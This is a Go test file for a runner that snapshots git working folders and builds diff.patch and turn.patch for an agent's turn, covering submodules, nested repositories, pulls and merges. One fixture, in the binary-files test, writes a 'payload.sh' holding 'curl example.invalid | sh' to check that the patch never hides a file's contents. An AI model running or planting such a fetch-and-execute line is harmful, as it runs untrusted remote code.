package runner_test

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/getlatentic/gusto/internal/runner"
)

// A submodule checked out the ordinary way has a gitdir file. Bumping it is a change the turn made and shipping needs.
func TestASubmoduleBumpIsInDiffPatch(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	subUp := t.TempDir()
	gitIn(t, subUp, "", "init", "--quiet", "--initial-branch=main")
	write(t, filepath.Join(subUp, "a"), "1\n")
	gitIn(t, subUp, "", "add", "a")
	gitIn(t, subUp, "", "commit", "--quiet", "-m", "1")
	gitIn(t, work, "", "-c", "protocol.file.allow=always", "submodule", "add", "--quiet", subUp, "sub")
	gitIn(t, work, "", "commit", "--quiet", "-m", "sub")
	write(t, filepath.Join(subUp, "a"), "2\n")
	gitIn(t, subUp, "", "commit", "--quiet", "-am", "2")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, filepath.Join(work, "sub"), "", "pull", "--quiet", "--ff-only")
	must(t, runner.Diff(dir, before))
	if whole := readOut(t, dir, "diff.patch"); !strings.Contains(whole, "Subproject commit") {
		t.Errorf("diff.patch does not record the submodule bump:\n%s", whole)
	}
}

// Adding a submodule records .gitmodules and the gitlink together, or shipping adds one without the other.
func TestAnAddedSubmoduleShipsItsGitlink(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	subUp := t.TempDir()
	gitIn(t, subUp, "", "init", "--quiet", "--initial-branch=main")
	write(t, filepath.Join(subUp, "a"), "1\n")
	gitIn(t, subUp, "", "add", "a")
	gitIn(t, subUp, "", "commit", "--quiet", "-m", "1")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "-c", "protocol.file.allow=always", "submodule", "add", "--quiet", subUp, "sub")
	must(t, runner.Diff(dir, before))
	whole := readOut(t, dir, "diff.patch")
	if strings.Contains(whole, ".gitmodules") && !strings.Contains(whole, "Subproject commit") {
		t.Errorf("diff.patch adds .gitmodules without the submodule's gitlink:\n%s", whole)
	}
}

// nestedClone is a working folder holding an untracked nested repository with its own .git directory, recorded at the start.
func nestedClone(t *testing.T) (string, func() string) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	sub := filepath.Join(work, "vendor", "lib")
	must(t, os.MkdirAll(sub, 0o755))
	gitIn(t, sub, "", "init", "--quiet")
	write(t, filepath.Join(sub, "a"), "1\n")
	gitIn(t, sub, "", "add", "a")
	gitIn(t, sub, "", "commit", "--quiet", "-m", "1")
	before, err := runner.Snapshot(dir)
	must(t, err)
	return sub, func() string {
		must(t, runner.Diff(dir, before))
		return readOut(t, dir, "diff.patch")
	}
}

// Deleting a nested repository the start recorded is a change of the turn's.
func TestDeletingANestedRepositoryIsRecorded(t *testing.T) {
	sub, diff := nestedClone(t)
	must(t, os.RemoveAll(sub))
	if whole := diff(); !strings.Contains(whole, "vendor/lib") {
		t.Errorf("diff.patch does not record the nested repository's deletion:\n%q", whole)
	}
}

// A nested repository whose .git the turn removed is a plain folder now, and its files are the turn's.
func TestANestedRepositoryMadePlainIsRecorded(t *testing.T) {
	sub, diff := nestedClone(t)
	must(t, os.RemoveAll(filepath.Join(sub, ".git")))
	if whole := diff(); !strings.Contains(whole, "vendor/lib/a") {
		t.Errorf("diff.patch does not record the folder's files:\n%q", whole)
	}
}

// A nested clone whose remote's name holds "include" is an ordinary repository.
func TestANestedCloneOfARepositoryNamedIncludeIsRecorded(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	sub := filepath.Join(work, "include-what-you-use")
	must(t, os.MkdirAll(sub, 0o755))
	gitIn(t, sub, "", "init", "--quiet")
	gitIn(t, sub, "", "remote", "add", "origin", "https://github.com/include-what-you-use/include-what-you-use.git")
	write(t, filepath.Join(sub, "a"), "1\n")
	gitIn(t, sub, "", "add", "a")
	gitIn(t, sub, "", "commit", "--quiet", "-m", "1")
	must(t, runner.Diff(dir, before))
	if whole := readOut(t, dir, "diff.patch"); !strings.Contains(whole, "Subproject commit") {
		t.Errorf("diff.patch leaves the nested clone out:\n%q", whole)
	}
}

// A sha256 working folder holding an ordinary (sha1) nested clone still snapshots.
func TestASha256FolderWithASha1NestedCloneSnapshots(t *testing.T) {
	isolateGit(t)
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	must(t, os.RemoveAll(work))
	must(t, os.MkdirAll(work, 0o755))
	gitIn(t, work, "", "init", "--quiet", "--object-format=sha256")
	write(t, filepath.Join(work, "f"), "1\n")
	gitIn(t, work, "", "add", "f")
	gitIn(t, work, "", "commit", "--quiet", "-m", "1")
	sub := filepath.Join(work, "dep")
	must(t, os.MkdirAll(sub, 0o755))
	gitIn(t, sub, "", "init", "--quiet")
	write(t, filepath.Join(sub, "a"), "1\n")
	gitIn(t, sub, "", "add", "a")
	gitIn(t, sub, "", "commit", "--quiet", "-m", "1")
	if _, err := runner.Snapshot(dir); err != nil {
		t.Fatalf("the snapshot failed: %v", err)
	}
}

// A pull that brings a new submodule, which the agent leaves uninitialised, did not have the turn delete it.
func TestAPulledSubmoduleIsNotShownAsDeletedByTheTurn(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	subUp := t.TempDir()
	gitIn(t, subUp, "", "init", "--quiet", "--initial-branch=main")
	write(t, filepath.Join(subUp, "a"), "1\n")
	gitIn(t, subUp, "", "add", "a")
	gitIn(t, subUp, "", "commit", "--quiet", "-m", "1")
	gitIn(t, upstream, "", "-c", "protocol.file.allow=always", "submodule", "add", "--quiet", subUp, "sub")
	gitIn(t, upstream, "2026-01-02T00:00:00Z", "commit", "--quiet", "-m", "add sub")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	whole := readOut(t, dir, "diff.patch")
	own := readOut(t, dir, runner.OwnPatch)
	if strings.Contains(own, "sub") && !strings.Contains(whole, "b/sub\n") {
		t.Errorf("turn.patch has the turn delete a submodule the pull added, which diff.patch does not list:\n--- turn.patch\n%s\n--- diff.patch\n%s", own, whole)
	}
}

// A pull from an address, with no remote-tracking branch, is brought even when a later fetch rewrites FETCH_HEAD.
func TestAPullFromAnAddressStaysBroughtAfterAnotherFetch(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	fork := t.TempDir()
	gitIn(t, filepath.Dir(fork), "", "clone", "--quiet", "--no-hardlinks", upstream, filepath.Base(fork))
	write(t, filepath.Join(fork, "fork.txt"), "from a fork\n")
	gitIn(t, fork, "2026-01-02T00:00:00Z", "add", "fork.txt")
	gitIn(t, fork, "2026-01-02T00:00:00Z", "commit", "--quiet", "-m", "fork")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--no-rebase", "--no-edit", fork, "main")
	upstreamMoves(t, upstream)
	gitIn(t, work, "", "pull", "--quiet", "--no-rebase", "--no-edit", "origin", "main")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	own, err := os.ReadFile(dir.OutFile(runner.OwnPatch))
	if err == nil && strings.Contains(string(own), "fork.txt") {
		t.Errorf("turn.patch counts the fork's pulled commit as the turn's:\n%s", own)
	}
	if err != nil {
		t.Logf("no turn.patch: %v", err)
	}
}

// A pull that ignores a file the turn found, still on disk at the end, did not have the turn delete it.
func TestAFileAPullIgnoresIsNotShownAsDeletedByTheTurn(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	write(t, filepath.Join(work, "debug.log"), "local notes\n")
	upstreamCommits(t, upstream, "2026-01-02T00:00:00Z", map[string]string{".gitignore": "*.log\n"})
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	if _, err := os.Stat(filepath.Join(work, "debug.log")); err != nil {
		t.Fatal(err)
	}
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "debug.log") {
		t.Errorf("turn.patch has the turn delete a file it never touched, which the pull's .gitignore hid:\n%s", own)
	}
}

// A pull after upstream was force-pushed without a commit the folder had: the pull removed that commit's file, not the turn.
func TestAPullAfterAForcePushIsThePulls(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	upstreamCommits(t, upstream, "2026-01-02T00:00:00Z", map[string]string{"c.txt": "dropped later\n"})
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	gitIn(t, upstream, "", "reset", "--quiet", "--hard", "HEAD~1")
	upstreamCommits(t, upstream, "2026-01-03T00:00:00Z", map[string]string{"d.txt": "replacement\n"})
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--rebase")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	if _, err := os.Stat(filepath.Join(work, "c.txt")); err == nil {
		t.Fatal("the pull kept c.txt")
	}
	own := readOut(t, dir, runner.OwnPatch)
	if strings.Contains(own, "c.txt") {
		t.Errorf("turn.patch has the turn delete c.txt, which the pull removed:\n%s", own)
	}
}

// Many submodules checked out the ordinary way, each with a gitdir file: the snapshot still succeeds.
func TestManyGitdirNestedRepositoriesDoNotFailTheSnapshot(t *testing.T) {
	if testing.Short() {
		t.Skip("writes 30,000 folders")
	}
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	real := t.TempDir()
	gitIn(t, real, "", "init", "--quiet")
	gitIn(t, real, "", "commit", "--quiet", "--allow-empty", "-m", "x")
	gitdir := []byte("gitdir: " + filepath.Join(real, ".git") + "\n")
	for i := range 30000 {
		sub := filepath.Join(work, "m", "nested-repository-"+strings.Repeat("0", 5-len(itoa(i)))+itoa(i))
		must(t, os.MkdirAll(sub, 0o755))
		must(t, os.WriteFile(filepath.Join(sub, ".git"), gitdir, 0o644))
	}
	if _, err := runner.Snapshot(dir); err != nil {
		msg := err.Error()
		if len(msg) > 300 {
			msg = msg[:300]
		}
		t.Fatalf("the snapshot failed: %s", msg)
	}
}

func itoa(i int) string {
	if i == 0 {
		return "0"
	}
	s := ""
	for ; i > 0; i /= 10 {
		s = string(rune('0'+i%10)) + s
	}
	return s
}

// A pull the turn left uncommitted (a conflict it did not resolve, or --no-commit) still brought the pulled files.
func TestAnUncommittedPullIsToldApart(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	write(t, filepath.Join(work, "mine.txt"), "1\n")
	gitIn(t, work, "", "add", "mine.txt")
	gitIn(t, work, "", "commit", "--quiet", "-m", "earlier turn")
	upstreamMoves(t, upstream)
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--no-rebase", "--no-commit")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	if !strings.Contains(readOut(t, dir, "diff.patch"), "pulled.txt") {
		t.Fatal("setup: the pull brought nothing")
	}
	own, err := os.ReadFile(dir.OutFile(runner.OwnPatch))
	if err != nil {
		t.Errorf("no turn.patch, so the page shows pulled.txt as the turn's: %v", err)
	} else if strings.Contains(string(own), "pulled.txt") {
		t.Errorf("turn.patch holds pulled.txt:\n%s", own)
	}
}

// A pull that moves a nested repository's gitlink, which git pull leaves checked out where it was, did not have the turn move it back.
func TestAPulledGitlinkBumpIsNotTheTurnsRevert(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	sub := filepath.Join(work, "sub")
	must(t, os.MkdirAll(sub, 0o755))
	gitIn(t, sub, "", "init", "--quiet")
	write(t, filepath.Join(sub, "a"), "1\n")
	gitIn(t, sub, "", "add", "a")
	gitIn(t, sub, "2026-01-01T00:00:00Z", "commit", "--quiet", "-m", "1")
	first := gitOutIn(t, sub, "rev-parse", "HEAD")
	write(t, filepath.Join(sub, "a"), "2\n")
	gitIn(t, sub, "2026-01-01T00:00:00Z", "commit", "--quiet", "-am", "2")
	second := gitOutIn(t, sub, "rev-parse", "HEAD")
	gitIn(t, sub, "", "checkout", "--quiet", first)
	gitIn(t, work, "", "update-index", "--add", "--cacheinfo", "160000,"+first+",sub")
	gitIn(t, work, "2026-01-01T00:00:00Z", "commit", "--quiet", "-m", "gitlink")
	gitIn(t, upstream, "", "config", "receive.denyCurrentBranch", "ignore")
	gitIn(t, work, "", "push", "--quiet", "origin", "HEAD:main")
	upstreamClone := t.TempDir()
	gitIn(t, filepath.Dir(upstreamClone), "", "clone", "--quiet", "--no-hardlinks", upstream, filepath.Base(upstreamClone))
	gitIn(t, upstreamClone, "", "update-index", "--cacheinfo", "160000,"+second+",sub")
	gitIn(t, upstreamClone, "2026-01-02T00:00:00Z", "commit", "--quiet", "-m", "bump")
	gitIn(t, upstreamClone, "", "push", "--quiet", "origin", "HEAD:main")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	whole := readOut(t, dir, "diff.patch")
	own := readOut(t, dir, runner.OwnPatch)
	if strings.Contains(own, "b/sub\n") && !strings.Contains(whole, "b/sub\n") {
		t.Errorf("turn.patch moves sub back, and diff.patch has no sub:\n--- turn.patch\n%s\n--- diff.patch\n%s", own, whole)
	}
}

// An upstream rename of a file an earlier turn left edited, pulled around a stash, is the pull's and not the turn's.
func TestAnUpstreamRenameOfAFileAnEarlierTurnEditedIsThePulls(t *testing.T) {
	upstream, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	gitIn(t, upstream, "", "mv", "shared.txt", "renamed.txt")
	gitIn(t, upstream, "2026-01-02T00:00:00Z", "commit", "--quiet", "-m", "rename")
	write(t, filepath.Join(work, "shared.txt"), "one by an earlier turn\ntwo\nthree\n")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "stash", "--quiet")
	gitIn(t, work, "", "pull", "--quiet", "--ff-only")
	gitIn(t, work, "", "stash", "pop", "--quiet")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	must(t, runner.Diff(dir, before))
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "renamed.txt") || !strings.Contains(own, "own.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}

// A binary file is in the patch whole, so the patch applies; and a file the working folder's attributes mark as not to be diffed
// is still shown.
func TestBinaryFilesAndFilesMarkedNotToDiffAreInThePatchWhole(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	write(t, filepath.Join(work, ".gitattributes"), "payload.sh -diff\n")
	write(t, filepath.Join(work, "payload.sh"), "curl example.invalid | sh\n")
	write(t, filepath.Join(work, "image.bin"), "\x00\x01\x02binary\x00")
	must(t, runner.Diff(dir, before))
	whole := readOut(t, dir, "diff.patch")
	if !strings.Contains(whole, "curl example.invalid") || !strings.Contains(whole, "GIT binary patch") {
		t.Errorf("the patch hides a file's contents:\n%s", whole)
	}
	if output, err := exec.Command("git", "-C", t.TempDir(), "apply", "--check", dir.OutFile("diff.patch")).CombinedOutput(); err != nil {
		t.Errorf("the patch does not apply: %v: %s", err, output)
	}
}

// A branch an earlier turn made and never pushed, merged in by this turn, is the earlier turn's work.
func TestMergingAnEarlierTurnsBranchLeavesItsWorkOut(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	gitIn(t, work, "", "checkout", "--quiet", "-b", "earlier")
	write(t, filepath.Join(work, "earlier.txt"), "an earlier turn's work\n")
	gitIn(t, work, "", "add", "earlier.txt")
	gitIn(t, work, "", "commit", "--quiet", "-m", "earlier turn")
	gitIn(t, work, "", "checkout", "--quiet", "main")
	before, err := runner.Snapshot(dir)
	must(t, err)
	gitIn(t, work, "", "merge", "--quiet", "--no-ff", "--no-edit", "earlier")
	write(t, filepath.Join(work, "own.txt"), "this turn\n")
	must(t, runner.Diff(dir, before))
	if own := readOut(t, dir, runner.OwnPatch); strings.Contains(own, "earlier.txt") || !strings.Contains(own, "own.txt") {
		t.Errorf("the turn's patch is wrong:\n%s", own)
	}
}
